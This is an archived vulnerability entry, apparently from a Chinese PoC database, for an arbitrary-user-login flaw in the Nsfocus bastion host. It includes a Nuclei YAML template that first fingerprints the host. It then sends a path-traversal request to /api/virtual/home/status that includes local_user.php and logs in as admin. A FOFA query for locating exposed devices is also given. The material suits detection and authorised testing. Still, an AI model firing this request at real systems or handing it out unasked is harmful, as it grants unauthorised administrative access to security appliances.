---
title: 'nsfocus-auth-bypass: Nsfocus - Arbitrary User Login'
cve: ''
severity: 高危
type: ''
vendor: 绿盟
product: Nsfocus
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/nsfocus-auth-bypass.yaml
biupoc_url: https://poc.biu.life/ti/fFN4982iNPyxiHJDXvSEg_tbsGe9K7JYwyu2qNoYKrXSY7DEO8PuZAc7dE3ocPUnmnc3GScNPvh8_-7chplqkXxcsh9MXEo
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/other/nsfocus-auth-bypass.yaml
- https://github.com/projectdiscovery/nuclei-templates
- https://s4e.io/tools/nsfocus-insecure-authorization
---

# nsfocus-auth-bypass: Nsfocus - Arbitrary User Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/fFN4982iNPyxiHJDXvSEg_tbsGe9K7JYwyu2qNoYKrXSY7DEO8PuZAc7dE3ocPUnmnc3GScNPvh8_-7chplqkXxcsh9MXEo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Nsfocus
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Nsfocus bastion host has an arbitrary user login vulnerability. Attackers can use the vulnerability to log in any user by including www/local_user.php

## PoC

```yaml
id: nsfocus-auth-bypass

info:
  name: Nsfocus - Arbitrary User Login
  author: ritikchaddha
  severity: high
  description: |
    Nsfocus bastion host has an arbitrary user login vulnerability. Attackers can use the vulnerability to log in any user by including www/local_user.php
  reference:
    - https://forum.butian.net/article/251
  metadata:
    max-request: 2
    verified: true
    fofa-query: body="/needUsbkey.php?username=" && "NSFOCUS"
  tags: nsfocus,auth-bypass,vuln

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET / HTTP/1.1
        Host: {{Hostname}}

    redirects: true
    max-redirects: 2
    matchers:
      - type: dsl
        dsl:
          - "contains(tolower(body), 'nsfocus')"
          - "contains(header, 'NSFOCUS')"
        condition: or
        internal: true

  - raw:
      - |
        GET /api/virtual/home/status?cat=../../../../../../../../../../../../../../usr/local/nsfocus/web/apache2/www/local_user.php&method=login&user_account=admin HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'status": 200'

      - type: word
        part: content_type
        words:
          - application/json
# digest: 4a0a0047304502207764dbdfd3de1f4c55fd7c86ac35bb900f5da28465c0c33091b038811be6aaf6022100ff98ac93cb98b7ac484bc093716f02f3530f8b313969f181c3d2bb97716bfbf8:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_nsfocus-auth-bypass-nsfocus-arbitrary-user-login.yaml`](../../pocs/2025/2025_nsfocus-auth-bypass-nsfocus-arbitrary-user-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/nsfocus-auth-bypass.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/other/nsfocus-auth-bypass.yaml
- https://github.com/projectdiscovery/nuclei-templates
- https://s4e.io/tools/nsfocus-insecure-authorization
